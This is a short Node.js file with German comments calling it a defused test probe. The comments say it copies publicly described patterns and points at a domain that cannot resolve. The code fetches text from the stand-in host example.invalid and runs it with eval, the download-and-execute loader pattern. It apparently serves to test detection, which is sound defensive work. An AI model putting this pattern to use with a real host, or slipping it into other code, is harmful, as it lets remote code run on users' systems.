// TESTPROBE, entschaerft. Selbst geschrieben nach oeffentlich beschriebenen Mustern.
// Die Domain example.invalid ist nicht aufloesbar. Nicht auf einem Server einsetzen.
// Muster: https.get, Antwort stueckweise gesammelt, am Ende eval.
const https = require("https");
https.get("https://example.invalid/j3", (res) => {
  let data = "";
  res.on("data", (chunk) => {
    data += chunk;
  });
  res.on("end", () => {
    eval(data);
  });
});
